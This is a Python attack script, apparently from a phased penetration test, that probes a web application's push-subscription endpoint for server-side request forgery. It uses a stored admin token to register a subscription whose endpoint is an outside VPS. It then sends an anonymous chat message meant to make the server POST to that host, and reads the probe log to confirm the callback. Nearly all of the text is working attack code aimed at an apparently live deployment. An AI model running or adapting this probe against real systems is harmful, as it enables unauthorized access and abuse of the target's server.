#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Phase23 candidate A: does POST /api/push/subscribe endpoint trigger a server-side POST (web-push)?

NOT RUN BY DEFAULT. Requires operator approval (writes 1 push subscription + 1 chat message).

Usage:
  python phase23/p23a_push_ssrf.py --mode subscribe   --endpoint http://VPS_IP/pp
  python phase23/p23a_push_ssrf.py --mode trigger     --tag k7f2q9m
  python phase23/p23a_push_ssrf.py --mode unsubscribe --endpoint http://VPS_IP/pp

What it does:
  subscribe  : generate P-256 key (openssl), POST /api/push/subscribe (admin token)
               {endpoint, p256dh, auth}; save key/endpoint to phase23/evidence/p23a_push_sub.json
  trigger    : anonymous POST /api/chat/send to session pz2026_<tag>_kftzc (agentAccount=kftzc)
               -> expected to make server send web-push POST to subscribed endpoints
  unsubscribe: POST /api/push/unsubscribe {endpoint} (rollback)

After subscribe+trigger, check the VPS probe log for an incoming POST (method/path/headers).
"""
import argparse
import base64
import json
import os
import secrets
import subprocess
import sys
import tempfile
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, ".."))
sys.path.insert(0, os.path.join(ROOT, "phase4"))
import bbr_client as bc  # noqa: E402

PROXY = "http://127.0.0.1:7897"
EV = os.path.join(HERE, "evidence")
SUB_JSON = os.path.join(EV, "p23a_push_sub.json")


def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode("ascii")


def gen_p256():
    """Return (p256dh_b64u, auth_b64u) using openssl SPKI DER (last 65 bytes = uncompressed point)."""
    with tempfile.TemporaryDirectory() as td:
        key = os.path.join(td, "k.pem")
        der = os.path.join(td, "k.der")
        subprocess.run(["openssl", "ecparam", "-name", "prime256v1", "-genkey", "-noout", "-out", key],
                       check=True, capture_output=True)
        subprocess.run(["openssl", "ec", "-in", key, "-pubout", "-outform", "DER", "-out", der],
                       check=True, capture_output=True)
        raw = open(der, "rb").read()
    point = raw[-65:]
    assert point[0] == 0x04 and len(point) == 65, "unexpected SPKI tail"
    return b64u(point), b64u(secrets.token_bytes(16))


def admin_token():
    return open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()


def brief(r, limit=500):
    raw = r.get("body") or b""
    return {"status": r.get("status"), "len": len(raw), "ms": r.get("ms"),
            "error": r.get("error"), "body": raw[:limit].decode("utf-8", "replace")}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--mode", choices=["subscribe", "trigger", "unsubscribe"], required=True)
    ap.add_argument("--endpoint", default="http://104.248.156.75/pp")
    ap.add_argument("--tag", default="pz2026_" + secrets.token_hex(3))
    a = ap.parse_args()
    os.makedirs(EV, exist_ok=True)

    if a.mode == "subscribe":
        p256dh, auth = gen_p256()
        body = {"endpoint": a.endpoint, "p256dh": p256dh, "auth": auth}
        r = bc.send("POST", "/api/push/subscribe", token=admin_token(), json_body=body, proxy=PROXY, timeout=25)
        out = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"), "endpoint": a.endpoint, "resp": brief(r)}
        json.dump(out, open(SUB_JSON, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
        print(json.dumps(out, ensure_ascii=False)[:800])

    elif a.mode == "trigger":
        cust = "pz2026_" + a.tag
        session = "%s_kftzc" % cust
        body = {"sessionId": session, "agentAccount": "kftzc", "speakerType": 1,
                "content": "k7f2q9m", "customerName": cust}
        r = bc.send("POST", "/api/chat/send", json_body=body, proxy=PROXY, timeout=25)
        out = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"), "sessionId": session, "resp": brief(r),
               "note": "check VPS probe log for incoming POST within 30s"}
        p = os.path.join(EV, "p23a_push_trigger.json")
        json.dump(out, open(p, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
        print(json.dumps(out, ensure_ascii=False)[:800])

    else:  # unsubscribe
        r = bc.send("POST", "/api/push/unsubscribe", token=admin_token(),
                    json_body={"endpoint": a.endpoint}, proxy=PROXY, timeout=25)
        print(json.dumps(brief(r), ensure_ascii=False)[:500])


if __name__ == "__main__":
    main()
